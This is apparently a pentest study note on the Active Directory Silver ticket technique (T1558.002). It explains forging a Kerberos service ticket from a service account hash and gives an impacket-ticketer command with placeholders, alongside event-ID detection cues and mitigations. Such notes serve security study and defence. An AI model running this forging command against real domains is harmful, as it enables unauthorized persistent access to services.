---
note_id: AD-6-09
title: "Silver ticket"
type: technique
phase: persist
mitre: [T1558.002]
impact_tier: tier-0
state_modifying: false
tools: [mimikatz]
canvas_node_id: 91fc9d3873a2
tags: [active-directory, technique, phase/persist, mitre/T1558.002, tier-0]
---

# Silver ticket

**MITRE:** `T1558.002`  |  **Phase:** `persist`  |  **Tools:** `mimikatz`
> **Detection:** A 4769 for that service with no prior 4768.

---

### Affected object / attribute
**Service account key** (the target service’s password hash/AES key).

### Concept (deep)
Forge a **TGS** for a specific service with that service account’s key. The KDC is not contacted → **stealthier** than Golden, but scoped to the service (`MSSQLSvc`, `CIFS`, `HTTP`).

### Commands
```bash
impacket-ticketer -nthash <svc_hash> -domain-sid S-1-5-21-X \
  -domain corp.local -spn MSSQLSvc/sql.corp.local:1433 Administrator
```

### Detection
**4769** where the PAC group SIDs exceed AD truth; service account password rotation; AES-only service accounts.

---

## Connections
- **Parent MOC:** [[06 - Domain Persistence & Dominance]]
- **Upstream / Prerequisites:** [[DCSync]] *(service hash)*
- **Downstream / Next Steps:** [[M6 - Domain Dominance]] *(forged TGS)*
- **Related Concepts:** [[Golden ticket]], [[Diamond ticket]], [[Kerberoasting]]
- **Tools Used:** [[mimikatz]]
- **Visual Map:** [[AD.canvas]]
